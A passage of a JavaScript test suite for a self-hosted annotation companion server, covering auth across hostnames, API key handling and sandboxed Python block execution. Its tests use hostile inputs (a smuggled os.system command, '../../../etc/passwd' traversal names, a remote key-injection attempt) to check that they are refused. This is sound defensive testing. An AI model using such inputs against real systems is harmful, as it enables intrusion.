      const r = await POST(hb, '/signout', undefined, { ...REMOTE, cookie: adaCookie });
      assert.equal(r.status, 303);
      assert.equal(r.headers.location, '/pages');
      assert.match((r.headers['set-cookie'] || []).join('; '), /plugin_auth=; Max-Age=0/);
    });

    await test('the reading room renders the quotes and messages for an authed guest', async () => {
      const list = await GET(hb, '/pages', { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.match(list.body, new RegExp(`href="/p/${key}"`));
      assert.ok(list.body.includes(TITLE1));
      const p = await GET(hb, `/p/${key}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.equal(p.status, 200);
      assert.match(p.headers['content-type'], /text\/html/);
      assert.ok(p.body.includes(QUOTE1), 'the highlighted passage, as a blockquote');
      assert.ok(p.body.includes('The whole argument.'), 'the owner\'s comment');
      assert.ok(p.body.includes('Agreed — and the return leg? (fixed)'), 'the guest\'s reply');
      assert.ok(p.body.includes('MOCK claude reply.'), 'and what the bots said');
      assert.ok(p.body.includes(`<a href="${PAGE1}"`), 'the title links out to the article');
      assert.match(p.body, new RegExp(`value="${ownerThread.id}"`), 'a reply composer bound to the thread');
      assert.match(p.body, /value="__page__"/, 'and one for the page chat');
      assert.equal((p.body.match(/action="\/reply"/g) || []).length, 2, 'one composer per thread + page chat');
      assert.ok(!p.body.includes('<script src'), 'no build step, no external script');
      const missing = await GET(hb, `/p/${'0'.repeat(40)}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.equal(missing.status, 404);
    });

    // The drawer's commenter pills, as the only thing a scriptless view can be:
    // a rail of links. A margin narrowed to one person is therefore something a
    // reader can send somebody.
    await test('the reading room filters the margin by commenter, with a link', async () => {
      const read = q => GET(hb, `/p/${key}${q}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' })
        .then(r => r.body);
      const all = await read('');
      assert.match(all, /class="rail by"/, 'a rail, because more than one person has written here');
      assert.match(all, new RegExp(`href="/p/${key}\\?by=ada"`), 'one link per commenter');
      assert.match(all, new RegExp(`href="/p/${key}"[^>]*class="on"`), 'All is the one you are on');

      const mine = await read('?by=ada');
      assert.ok(mine.includes('Agreed — and the return leg? (fixed)'), 'her thread is here');
      assert.match(mine, new RegExp(`href="/p/${key}\\?by=ada"[^>]*class="on"`), 'and her pill says so');
      assert.ok(all.length >= mine.length, 'a filtered margin is never the bigger one');

      const nobody = await read('?by=nobody-at-all');
      assert.ok(nobody.includes('Nothing from nobody-at-all on this page'),
        'a filter that matches nothing says so, rather than "nothing highlighted yet"');
      assert.match(nobody, new RegExp(`<a href="/p/${key}">show everyone</a>`), '…and offers the way back');
    });

    await test('a composer post from the reading room appends and redirects back', async () => {
      const r = await FORM(hb, '/reply', {
        url: PAGE1, thread_id: ownerThread.id, text: 'Posted from the web view.', redirect: `/p/${key}`,
      }, { ...REMOTE, cookie: adaCookie });
      assert.equal(r.status, 303);
      assert.equal(r.headers.location, `/p/${key}#${ownerThread.id}`);
      const page = (await GET(hb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      const last = page.threads[0].msgs.at(-1);
      assert.equal(last.text, 'Posted from the web view.');
      assert.equal(last.author, 'ada-l', 'the cookie names the author');
      const refused = await FORM(hb, '/reply', {
        url: PAGE1, thread_id: '__page__', text: '@claude from the web view', redirect: `/p/${key}`,
      }, { ...REMOTE, cookie: adaCookie });
      assert.equal(refused.status, 303);
      assert.match(refused.headers.location,
        /^\/p\/[0-9a-f]{40}\?notice=the%20owner%20hasn/, 'the refusal rides back as a notice');
    });

    // The reading room is the phone, and the phone is where a reader actually
    // catches up on a page. It gets the same two states — one folded line at
    // the foot of the list, with what each thread settled — out of <details>
    // and a form post, because this view has no script and is not getting one.
    await test('the reading room resolves, folds the archive away, and shows what was settled', async () => {
      const before = await GET(hb, `/p/${key}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.ok(!before.body.includes('Resolved ('), 'nothing folded away while nothing is resolved');
      assert.match(before.body, /action="\/resolve"/, 'but every thread offers the button');

      const r = await FORM(hb, '/resolve', {
        url: PAGE1, thread_id: ownerThread.id, resolved: '1', redirect: `/p/${key}`,
      }, { ...REMOTE, cookie: adaCookie });
      assert.equal(r.status, 303, 'a form post redirects, it does not answer JSON');

      const after = await GET(hb, `/p/${key}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.match(after.body, /<details class="resolved-sec"><summary>Resolved \(1\)/,
        'one collapsed section at the foot of the list');
      assert.match(after.body, /class="card resolved"/, 'the card says what it is');
      assert.match(after.body, /class="digest"/, 'and leads with what the thread settled');
      assert.ok(after.body.includes(QUOTE1), 'the highlight is still shown — resolving never hides a passage');
      assert.match(after.body, /↺ reopen/, 'and the way back is right there');

      // an empty `resolved` field is how the reopen button says "off": a form
      // has no booleans, and "" must not read as truthy
      const back = await FORM(hb, '/resolve', {
        url: PAGE1, thread_id: ownerThread.id, resolved: '', redirect: `/p/${key}`,
      }, { ...REMOTE, cookie: adaCookie });
      assert.equal(back.status, 303);
      const reopened = await GET(hb, `/p/${key}`, { ...REMOTE, cookie: adaCookie, accept: 'text/html' });
      assert.ok(!reopened.body.includes('Resolved ('), 'back in the main list');
    });

    h.proc.kill();
  }

  // --- one owner identity, shared with the review docs --------------------
  // No PLUGIN_OWNER_PASSWORD here, which is how it really runs: the owner
  // credential comes from the review hub's own files (identity.mjs).
  {
    const idRoot = tmpRoot('identity');
    const idDir = path.join(idRoot, '.botference', 'plugin');
    fs.mkdirSync(idDir, { recursive: true });
    fs.writeFileSync(path.join(idDir, 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    const idSecrets = fs.mkdtempSync(path.join(os.tmpdir(), 'bfp-idsec-'));
    // a review hub that has approved devices before writes exactly this file
    const DEVICE_SECRET = crypto.randomBytes(24).toString('hex');
    fs.writeFileSync(path.join(idSecrets, '.review-hub-device-secret'), DEVICE_SECRET, { mode: 0o600 });
    const g = await startServer({
      root: idRoot,
      args: ['--hosted', '--no-agents'],
      env: { PLUGIN_PASSWORD: 'guest-pw', BOTFERENCE_SECRETS_DIR: idSecrets },
    });
    const gb = g.base;
    const REMOTE2 = { host: 'discuss.botference.com' };
    await POST(gb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });

    await test('the owner password is the review hub\'s own, generated where every paper reads it', async () => {
      const file = path.join(idSecrets, 'review-paper-secrets.json');
      const shared = JSON.parse(fs.readFileSync(file, 'utf8'));
      assert.ok(shared.owner && String(shared.owner).length >= 16,
        'one owner password, in the file hub.mjs hands to every paper as REVIEW_OWNER_PASSWORD');
      assert.equal(fs.statSync(file).mode & 0o777, 0o600);
      const r = await FORM(gb, '/auth', { handle: 'whoever', password: shared.owner, next: '/pages' }, REMOTE2);
      assert.equal(r.status, 303);
      const jar = cookieJar(r);
      assert.match(jar, /plugin_auth=\d+\.owner\.angadh\./);
      const me = await GET(gb, '/whoami', { ...REMOTE2, cookie: jar });
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' });
      assert.equal((await POST(gb, '/export', { url: PAGE1 }, { ...REMOTE2, cookie: jar })).status, 200,
        'and the owner-only routes open to it, from the phone');
    });

    await test('a browser the review hub already approved is the owner, with nothing typed', async () => {
      const mint = (exp, id, key = DEVICE_SECRET) =>
        `${exp}.${id}.${crypto.createHmac('sha256', key).update(`${exp}.${id}`).digest('hex')}`;
      const id = 'a1b2c3d4e5f6';
      const good = `hub_device=${mint(String(Date.now() + 1e6), id)}`;
      const me = await GET(gb, '/whoami', { ...REMOTE2, cookie: good });
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' },
        'a phone approved for review.botference.com is the owner at discuss.botference.com too');
      assert.equal((await POST(gb, '/verbosity', { level: 'short' }, { ...REMOTE2, cookie: good })).status, 200);
      // …and only genuinely signed, unexpired ones
      const wrongKey = `hub_device=${mint(String(Date.now() + 1e6), id, 'f'.repeat(48))}`;
      assert.equal((await GET(gb, '/whoami', { ...REMOTE2, cookie: wrongKey })).status, 401);
      const expired = `hub_device=${mint(String(Date.now() - 1000), id)}`;
      assert.equal((await GET(gb, '/whoami', { ...REMOTE2, cookie: expired })).status, 401);
    });

    await test('the guest password is still just a guest', async () => {
      const r = await FORM(gb, '/auth', { handle: 'ada', password: 'guest-pw', next: '/pages' }, REMOTE2);
      assert.equal(r.status, 303);
      const jar = cookieJar(r);
      assert.match(jar, /plugin_auth=\d+\.guest\.ada\./);
      const me = await GET(gb, '/whoami', { ...REMOTE2, cookie: jar });
      assert.equal(me.json.owner, false);
      assert.equal((await POST(gb, '/export', { url: PAGE1 }, { ...REMOTE2, cookie: jar })).status, 403);
    });

    // The rename moved the address, not the auth. Nothing in hosted.mjs looks
    // at WHICH public hostname a request arrived on — isLocalDirect only asks
    // whether it was localhost — and the hub's device cookie is scoped to the
    // parent domain, so it reaches every subdomain. Both doors, same rights.
    await test('the address before the rename is the same companion, with the same rights', async () => {
      const LEGACY = { host: 'plugin.botference.com' };
      const mint = (exp, id) =>
        `${exp}.${id}.${crypto.createHmac('sha256', DEVICE_SECRET).update(`${exp}.${id}`).digest('hex')}`;
      const dev = `hub_device=${mint(String(Date.now() + 1e6), 'a1b2c3d4e5f6')}`;
      const me = await GET(gb, '/whoami', { ...LEGACY, cookie: dev });
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' },
        'an approved device is the owner on the old hostname too');
      assert.equal((await GET(gb, '/whoami', LEGACY)).status, 401,
        'and the old door is still a door, not a way around the gate');
      const jar = cookieJar(await FORM(gb, '/auth',
        { handle: 'ada', password: 'guest-pw', next: '/pages' }, LEGACY));
      assert.match(jar, /plugin_auth=\d+\.guest\.ada\./);
      assert.ok(!/Domain=/i.test(jar),
        'sessions are host-only, so signing in on one hostname does not leak to the other');
    });

    // memorizer.botference.com is a SECOND DOOR onto this same process, exactly
    // as plugin.botference.com is: one more ingress rule in the tunnel, and
    // nothing in hosted.mjs looking at hostnames. What changes on that host is
    // only WHAT IS SERVED — `/` is the quiz — and what does not change is the
    // gate in front of it.
    await test('the vault\'s own hostname is a door, not a way around the gate', async () => {
      const MEMORIZER = { host: 'memorizer.botference.com' };
      const bare = await GET(gb, '/', { ...MEMORIZER, accept: 'text/html' });
      assert.equal(bare.status, 401, 'the quiz at / is as shut as the reading room');
      assert.match(bare.body, /<form method="POST" action="\/auth">/, 'and answers with the gate');
      const mint = (exp, id) =>
        `${exp}.${id}.${crypto.createHmac('sha256', DEVICE_SECRET).update(`${exp}.${id}`).digest('hex')}`;
      const dev = `hub_device=${mint(String(Date.now() + 1e6), 'a1b2c3d4e5f6')}`;
      const owner = await GET(gb, '/', { ...MEMORIZER, cookie: dev, accept: 'text/html' });
      assert.equal(owner.status, 200);
      assert.match(owner.body, /<title>Memorizer — botference<\/title>/,
        'an approved phone is the owner here too — the hub cookie is scoped to the parent domain');
      // …and a GUEST is still only a guest: the vault is owner-only wherever
      // it is served from
      const jar = cookieJar(await FORM(gb, '/auth',
        { handle: 'ada', password: 'guest-pw', next: '/' }, MEMORIZER));
      const guest = await GET(gb, '/', { ...MEMORIZER, cookie: jar, accept: 'text/html' });
      assert.equal(guest.status, 403, 'signing in is not being the owner');
      // the reading room is not served from this address at all
      const room = await GET(gb, '/pages', { ...MEMORIZER, cookie: dev, accept: 'text/html' });
      assert.equal(room.status, 302);
      assert.equal(room.headers.location, '/');
    });

    await test('localhost is still the owner here, with no cookie and no password', async () => {
      const me = await GET(gb, '/whoami');
      assert.deepEqual(me.json, { ok: true, hosted: true, owner: true, handle: 'angadh' });
      // and the proxy-header hardening still decides it, not the socket
      const viaTunnel = await GET(gb, '/whoami', { host: 'localhost', 'cf-connecting-ip': '203.0.113.9' });
      assert.equal(viaTunnel.status, 401);
    });

    g.proc.kill();
  }

  // --- API keys: written from this machine, never read back ---------------
  {
    const kRoot = tmpRoot('keys');
    const kDir = path.join(kRoot, '.botference', 'plugin');
    fs.mkdirSync(kDir, { recursive: true });
    fs.writeFileSync(path.join(kDir, 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    const kSecrets = fs.mkdtempSync(path.join(os.tmpdir(), 'bfp-keysec-'));
    const envDump = path.join(kRoot, 'bridge-env.jsonl');
    const kLog = path.join(kRoot, 'bridge-log.jsonl');
    const k = await startServer({
      root: kRoot,
      env: {
        BOTFERENCE_SECRETS_DIR: kSecrets,
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: kLog, MOCK_ENV_DUMP: envDump, MOCK_TURN_DELAY_MS: '40',
        PLUGIN_SID_WAIT_MS: '400',
        // an ambient key AND an ambient sibling auth source, as a shell that
        // exported them would leave behind
        ANTHROPIC_API_KEY: 'ambient-should-never-be-used',
        ANTHROPIC_AUTH_TOKEN: 'ambient-token-should-never-be-used',
        CLAUDE_CODE_USE_BEDROCK: '1',
      },
    });
    const kb = k.base;
    const KEYFILE = path.join(kSecrets, 'discuss-keys.json');
    const CLAUDE_KEY = 'sk-ant-test-0123456789';
    const CODEX_KEY = 'sk-openai-test-9876543210';
    // Spawn a bridge and report the environment it was handed. Leaves the
    // bridge IDLE on the way out: a key change only restarts a bridge that is
    // not mid-turn, so a test that returned while one was running would leave
    // the next one asserting against the previous spawn's environment.
    const settle = () => waitFor(
      async () => (await GET(kb, '/health')).json.queue === 0, 'the bridge to go idle');
    const bridgeEnv = async (text) => {
      fs.writeFileSync(envDump, '');
      await POST(kb, '/page', { url: PAGE2, title: 'Keys', site: 'k.test' });
      await POST(kb, '/reply', { url: PAGE2, thread_id: '__page__', text });
      const line = await waitFor(
        () => (fs.existsSync(envDump) && fs.readFileSync(envDump, 'utf8').trim().split('\n')[0]) || null,
        'the bridge to be spawned and dump its env');
      await settle();
      return JSON.parse(line);
    };

    await test('a fresh companion holds no keys and says so without inventing one', async () => {
      const r = await GET(kb, '/keys');
      assert.deepEqual(r.json, {
        ok: true, claude: 'unset', codex: 'unset',
        modes: { claude: 'auto', codex: 'auto' },
      });
      assert.equal(fs.existsSync(KEYFILE), false, 'and writes no file until there is something to keep');
    });

    await test('auto with no key spawns the bridge with the variable ABSENT', async () => {
      const env = await bridgeEnv('@claude first turn, no keys anywhere');
      assert.deepEqual(env.present, [],
        'no key and no OTHER auth source reaches the CLIs — the ambient ones are stripped, '
        + 'because the mode is the answer, not whatever was lying around in a shell. '
        + 'An ANTHROPIC_AUTH_TOKEN left behind would override the subscription just as a key would');
      assert.equal('ANTHROPIC_API_KEY' in env.values, false);
    });

    await test('a key is stored 0600 and can never be read back', async () => {
      const r = await POST(kb, '/keys', { agent: 'claude', key: CLAUDE_KEY });
      assert.equal(r.status, 200);
      assert.equal(r.json.claude, 'set');
      assert.equal(r.json.codex, 'unset');
      assert.equal(JSON.stringify(r.json).includes(CLAUDE_KEY), false,
        'the answer says "set", never the key');
      const got = await GET(kb, '/keys');
      assert.deepEqual(got.json, {
        ok: true, claude: 'set', codex: 'unset',
        modes: { claude: 'auto', codex: 'auto' },
      });
      assert.equal(fs.statSync(KEYFILE).mode & 0o777, 0o600);
      assert.ok(fs.readFileSync(KEYFILE, 'utf8').includes(CLAUDE_KEY), 'it really was kept');
      // and it is nowhere it could leak
      const models = await GET(kb, '/models');
      assert.equal(JSON.stringify(models.json).includes(CLAUDE_KEY), false);
      assert.deepEqual(models.json.keys.modes, { claude: 'auto', codex: 'auto' });
      assert.equal(models.json.keys.claude, 'set');
    });

    await test('auto with a key hands exactly that key to the CLI that reads it', async () => {
      await POST(kb, '/keys', { agent: 'codex', key: CODEX_KEY });
      const env = await bridgeEnv('@claude now with keys stored');
      assert.deepEqual(env.present.sort(), ['ANTHROPIC_API_KEY', 'OPENAI_API_KEY'],
        'the two keys, and nothing else that could answer the same question');
      assert.equal(env.values.ANTHROPIC_API_KEY, CLAUDE_KEY, 'claude reads ANTHROPIC_API_KEY');
      assert.equal(env.values.OPENAI_API_KEY, CODEX_KEY, 'codex reads OPENAI_API_KEY');
    });

    await test('subscription mode keeps the key but never lets it into the env', async () => {
      const r = await POST(kb, '/key-mode', { agent: 'claude', mode: 'subscription' });
      assert.equal(r.status, 200);
      assert.equal(r.json.claude, 'set', 'the key is still stored — this is a preference, not a delete');
      assert.equal(r.json.modes.claude, 'subscription');
      const env = await bridgeEnv('@claude on the subscription now');
      assert.deepEqual(env.present, ['OPENAI_API_KEY'], 'only the agent that still wants a key gets one');
      assert.equal('ANTHROPIC_API_KEY' in env.values, false,
        'absent, not empty: an empty key is a different thing to a CLI than no key');
      assert.ok(fs.readFileSync(KEYFILE, 'utf8').includes(CLAUDE_KEY), 'and the key survived the round trip');
    });

    await test('removing a key is a real delete, and auto goes straight back to the subscription', async () => {
      await POST(kb, '/key-mode', { agent: 'claude', mode: 'auto' });
      const r = await POST(kb, '/keys/remove', { agent: 'claude' });
      assert.equal(r.status, 200);
      assert.equal(r.json.removed, true);
      assert.equal(r.json.claude, 'unset');
      assert.equal(fs.readFileSync(KEYFILE, 'utf8').includes(CLAUDE_KEY), false,
        'gone from the file, not merely overwritten with a blank');
      const env = await bridgeEnv('@claude back on the subscription for good');
      assert.deepEqual(env.present, ['OPENAI_API_KEY']);
      assert.equal('ANTHROPIC_API_KEY' in env.values, false, 'absent, not empty');
      const again = await POST(kb, '/keys/remove', { agent: 'claude' });
      assert.equal(again.json.removed, false, 'removing nothing is fine, and says so');
    });

    await test('a key mode of "key" with nothing stored falls back rather than sending a blank', async () => {
      await POST(kb, '/key-mode', { agent: 'claude', mode: 'key' });
      const env = await bridgeEnv('@claude asked for a key it does not have');
      assert.equal('ANTHROPIC_API_KEY' in env.values, false);
      await POST(kb, '/key-mode', { agent: 'claude', mode: 'auto' });
    });

    await test('nonsense is refused before it reaches the file', async () => {
      assert.equal((await POST(kb, '/keys', { agent: 'gemini', key: 'x' })).status, 400);
      assert.equal((await POST(kb, '/keys', { agent: 'claude', key: '   ' })).status, 400);
      assert.equal((await POST(kb, '/key-mode', { agent: 'claude', mode: 'whenever' })).status, 400);
      const still = await GET(kb, '/keys');
      assert.equal(still.json.claude, 'unset');
    });

    await test('a key never crosses the tunnel, not even for the owner', async () => {
      // every shape of remote request, including one that IS the owner
      const proxied = [
        { host: 'discuss.botference.com' },
        { host: 'discuss.botference.com', 'cf-connecting-ip': '203.0.113.9' },
        { host: 'localhost', 'cf-connecting-ip': '203.0.113.9' },
        { host: 'localhost', 'x-forwarded-for': '203.0.113.9' },
      ];
      for (const h of proxied) {
        // This companion is not hosted, so a name that is not this machine's is now refused (421) by the Host
        // check before any route is reached; a name that is this machine's (here: with the right port) reaches
        // the route, which refuses it itself (403). Either way nothing is set.
        const here = h.host === 'localhost' ? { ...h, host: 'localhost:' + new URL(kb).port } : h;
        const w = await POST(kb, '/keys', { agent: 'codex', key: 'sk-stolen' }, here);
        if (w.status === 421) assert.equal(here.host === h.host && h.host !== 'localhost', true, 'only a foreign name is refused by name');
        else {
          assert.equal(w.status, 403, JSON.stringify(h));
          assert.deepEqual(w.json, { ok: false, error: 'API keys can only be set from this machine' });
        }
        const refused = r => [403, 421].includes(r.status);
        assert.ok(refused(await GET(kb, '/keys', here)), 'not even the status');
        assert.ok(refused(await POST(kb, '/keys/remove', { agent: 'codex' }, here)));
        assert.ok(refused(await POST(kb, '/key-mode', { agent: 'codex', mode: 'key' }, here)));
      }
      const untouched = await GET(kb, '/keys');
      assert.equal(untouched.json.codex, 'set', 'and nothing a remote caller sent was applied');
      assert.equal(fs.readFileSync(KEYFILE, 'utf8').includes('sk-stolen'), false);
    });

    await test('the bridge log never contains a key', async () => {
      assert.equal(fs.readFileSync(kLog, 'utf8').includes(CODEX_KEY), false);
      assert.equal(fs.readFileSync(kLog, 'utf8').includes(CLAUDE_KEY), false);
      assert.equal(k.out().includes(CODEX_KEY), false, 'nor does anything the companion printed');
    });

    k.proc.kill();
  }

  // --- running a ```python block ------------------------------------------
  // The whole feature is "this runs on your Mac as you", so the tests are
  // mostly about the things that must NOT happen: code arriving on the wire,
  // a guest reaching it, output growing without bound, a run that will not
  // stop, and files surviving the message that owned them.
  {
    const havePython = (() => {
      try {
        const r = spawnSync('python3', ['-c', 'pass'], { stdio: 'ignore' });
        return !r.error && r.status === 0;
      } catch { return false; }
    })();
    if (!havePython) {
      console.log('\n  ####  SKIPPING every /run test: no python3 on PATH  ####');
      console.log('  ####  install python3 (or put it on PATH) and run this file again  ####\n');
    }
    // matplotlib is not a dependency of this repo and the figure path does not
    // need one: a snippet that writes its own png exercises the harvest just as
    // well. Where matplotlib IS installed, the plt.show() wrapper is checked too.
    const haveMpl = havePython && (() => {
      try {
        const r = spawnSync('python3', ['-c', 'import matplotlib'], { stdio: 'ignore' });
        return !r.error && r.status === 0;
      } catch { return false; }
    })();
    const runTest = (name, fn) => (havePython ? test(name, fn) : Promise.resolve());

    const runRoot = tmpRoot('run');
    const runPlugin = path.join(runRoot, '.botference', 'plugin');
    // a short timeout, so "a runaway loop is killed" costs two seconds
    const r0 = await startServer({ root: runRoot, args: ['--no-agents'], env: { PLUGIN_RUN_TIMEOUT_MS: '2000' } });
    const rb = r0.base;
    const RKEY = crypto.createHash('sha1').update(PAGE1).digest('hex');
    const runDirOf = id => path.join(runPlugin, 'runs', RKEY, id);
    // a message with the block in it, and the address that names it back
    async function seed(text) {
      const t = (await POST(rb, '/thread', {
        url: PAGE1, quote: `q-${Math.random()}`, prefix: '', suffix: '', msg: { text },
      })).json.thread;
      return { thread_id: t.id, ts: t.msgs[0].ts, url: PAGE1 };
    }
    const py = code => '```python\n' + code + '\n```';
    const readMsg = async at => {
      const page = (await GET(rb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      const thread = page.threads.find(t => t.id === at.thread_id);
      return thread.msgs.find(m => m.ts === at.ts);
    };

    await POST(rb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });

    await test('the companion says whether a block may be run at all', async () => {
      const r = await GET(rb, '/run');
      assert.equal(r.status, 200);
      assert.equal(r.json.enabled, true);
      assert.equal(r.json.timeout_ms, 2000);
    });

    await runTest('a python block runs and what it printed lands on the message', async () => {
      const at = await seed('Try this:\n\n' + py('print("hello from the block")'));
      const r = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.equal(r.status, 200);
      assert.equal(r.json.run.status, 'ok');
      assert.equal(r.json.run.exit, 0);
      assert.equal(r.json.run.stdout, 'hello from the block\n');
      assert.match(r.json.run.python, /^3\./, 'the interpreter that actually ran it');
      const msg = await readMsg(at);
      assert.equal(msg.kind, undefined, 'still an ordinary message');
      assert.equal(msg.runs['0'].stdout, 'hello from the block\n', 'and the result survives a refetch');
      assert.ok(fs.existsSync(runDirOf(msg.runs['0'].run_id)), 'with a directory of its own');
    });

    await runTest('stderr and a non-zero exit come back as themselves', async () => {
      const at = await seed(py('import sys\nsys.stderr.write("that went wrong\\n")\nsys.exit(3)'));
      const r = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.equal(r.json.run.status, 'error');
      assert.equal(r.json.run.exit, 3);
      assert.match(r.json.run.stderr, /that went wrong/);
    });

    await runTest('the block that runs is the one the index names — and the code is the STORED code', async () => {
      const at = await seed([
        'first, some javascript:', '```js', 'console.log("never")', '```',
        'then two python blocks:', py('print("block one")'), py('print("block two")'),
      ].join('\n'));
      const second = await POST(rb, '/run', { ...at, block_index: 2 });
      assert.equal(second.json.run.stdout, 'block two\n');
      assert.equal(second.json.block_index, 2);
      // a request that carries code of its own is a request that carries
      // nothing: the companion reads the message, never the body
      const smuggled = await POST(rb, '/run', {
        ...at, block_index: 1,
        code: 'import os; os.system("echo pwned")', text: 'print("pwned")', snippet: 'print("pwned")',
      });
      assert.equal(smuggled.json.run.stdout, 'block one\n');
      assert.ok(!/pwned/.test(smuggled.json.run.stdout + smuggled.json.run.stderr));
      // the javascript block is numbered like everything else, and refused
      const js = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.equal(js.status, 400);
      assert.match(js.json.error, /not python/);
      const missing = await POST(rb, '/run', { ...at, block_index: 9 });
      assert.equal(missing.status, 400);
      assert.match(missing.json.error, /no code block #9/);
    });

    await runTest('a figure is captured, stored beside the run, and served only through the gate', async () => {
      // a 1×1 png the snippet writes itself — the harvest is what is under
      // test, not matplotlib (which this repo does not depend on)
      const at = await seed(py([
        'import base64',
        'png = base64.b64decode(b"iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")',
        'open("plot.png", "wb").write(png)',
        'print("drew one")',
      ].join('\n')));
      const r = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.deepEqual(r.json.run.figures, ['plot.png']);
      const id = r.json.run.run_id;
      assert.ok(fs.existsSync(path.join(runDirOf(id), 'plot.png')));

      const raw = await GET(rb, `/run-figure?key=${RKEY}&run=${id}&name=plot.png`);
      assert.equal(raw.status, 200);
      assert.equal(raw.headers['content-type'], 'image/png');
      const json = await GET(rb, `/run-figure?url=${encodeURIComponent(PAGE1)}&run=${id}&name=plot.png&as=json`);
      assert.match(json.json.data_url, /^data:image\/png;base64,iVBOR/, 'the extension gets a data: url');
      // the address is validated into a shape that cannot leave the directory
      for (const bad of ['../../../etc/passwd', 'plot.png/../../x', 'snippet.py']) {
        const r2 = await GET(rb, `/run-figure?key=${RKEY}&run=${id}&name=${encodeURIComponent(bad)}`);
        assert.equal(r2.status, 400, bad);
      }
      assert.equal((await GET(rb, `/run-figure?key=${RKEY}&run=r-zzzz-aaaaaa&name=plot.png`)).status, 404);
    });

    if (haveMpl) {
      await runTest('plt.show() saves the figure instead of trying to open a window', async () => {
        const at = await seed(py([
          'import matplotlib.pyplot as plt',
          'plt.plot([1, 2, 3], [2, 1, 3])',
          'plt.show()',
        ].join('\n')));
        const r = await POST(rb, '/run', { ...at, block_index: 0 });
        assert.equal(r.json.run.status, 'ok');
        assert.ok(r.json.run.figures.length >= 1, 'a figure came out of a show()');
      });
    }

    await runTest('a re-run REPLACES the result and the directory under it', async () => {
      const at = await seed(py('import random\nprint(random.random())'));
      const first = (await POST(rb, '/run', { ...at, block_index: 0 })).json.run;
      const second = (await POST(rb, '/run', { ...at, block_index: 0 })).json.run;
      assert.notEqual(first.run_id, second.run_id);
      assert.equal(fs.existsSync(runDirOf(first.run_id)), false, 'the old run is gone from disk');
      assert.ok(fs.existsSync(runDirOf(second.run_id)));
      const msg = await readMsg(at);
      assert.equal(Object.keys(msg.runs).length, 1, 'one result per block, always');
      assert.equal(msg.runs['0'].run_id, second.run_id);
    });

    await runTest('a run that will not stop is stopped, and says so', async () => {
      const at = await seed(py('import time\nprint("started", flush=True)\nwhile True:\n    time.sleep(0.05)'));
      const t0 = Date.now();
      const r = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.equal(r.json.run.status, 'timeout');
      assert.ok(Date.now() - t0 < 15000, 'and it was the timeout that ended it, not patience');
      assert.match(r.json.run.stdout, /started/, 'what it printed first is kept');
      assert.match(r.json.run.stderr, /stopped after 2s/);
    });

    await runTest('output is cut at 64KB, and the note says it was', async () => {
      const at = await seed(py('import sys\nsys.stdout.write("x" * 200000)\nsys.stderr.write("y" * 200000)'));
      const r = await POST(rb, '/run', { ...at, block_index: 0 });
      assert.equal(r.json.run.stdout_truncated, true);
      assert.equal(r.json.run.stderr_truncated, true);
      assert.ok(r.json.run.stdout.length < 70000, `kept ${r.json.run.stdout.length} bytes`);
      assert.match(r.json.run.stdout, /…truncated \(200000 bytes of output in all\)$/);
    });

    await runTest('nothing a run left behind survives the message it belonged to', async () => {
      const at = await seed(py('print("keep me for a moment")'));
      const id = (await POST(rb, '/run', { ...at, block_index: 0 })).json.run.run_id;
      assert.ok(fs.existsSync(runDirOf(id)));
      await POST(rb, '/delete', { url: PAGE1, thread_id: at.thread_id, ts: at.ts });
      assert.equal(fs.existsSync(runDirOf(id)), false, 'deleting the message deletes its run');

      const at2 = await seed(py('print("and this one for the page")'));
      const id2 = (await POST(rb, '/run', { ...at2, block_index: 0 })).json.run.run_id;
      await POST(rb, '/delete', { url: PAGE1, thread_id: at2.thread_id });
      assert.equal(fs.existsSync(runDirOf(id2)), false, 'and deleting the thread deletes its messages\' runs');

      const at3 = await seed(py('print("and this one for the whole page")'));
      const id3 = (await POST(rb, '/run', { ...at3, block_index: 0 })).json.run.run_id;
      await POST(rb, '/delete-page', { url: PAGE1 });
      assert.equal(fs.existsSync(path.join(runPlugin, 'runs', RKEY)), false,
        'and deleting the page takes the whole lot');
      assert.equal(fs.existsSync(runDirOf(id3)), false);
      await POST(rb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    });

    await runTest('editing a message drops the results of code it no longer contains', async () => {
      const at = await seed(py('print("before the edit")'));
      const id = (await POST(rb, '/run', { ...at, block_index: 0 })).json.run.run_id;
      await POST(rb, '/edit', { url: PAGE1, thread_id: at.thread_id, ts: at.ts, text: py('print("after")') });
      const msg = await readMsg(at);
      assert.equal(msg.runs, undefined, 'a stale result under changed code is a lie');
      assert.equal(fs.existsSync(runDirOf(id)), false);
    });

    r0.proc.kill();

    // --- the opt-out ------------------------------------------------------
    await test('run_python:false takes the whole feature away', async () => {
      const offRoot = tmpRoot('run-off');
      const offDir = path.join(offRoot, '.botference', 'plugin');
      fs.mkdirSync(offDir, { recursive: true });
      fs.writeFileSync(path.join(offDir, 'config.json'),
        JSON.stringify({ author: 'angadh', run_python: false }, null, 2));
      const off = await startServer({ root: offRoot, args: ['--no-agents'] });
      const cfg = await GET(off.base, '/run');
      assert.equal(cfg.json.enabled, false, 'so the drawer never draws the button');
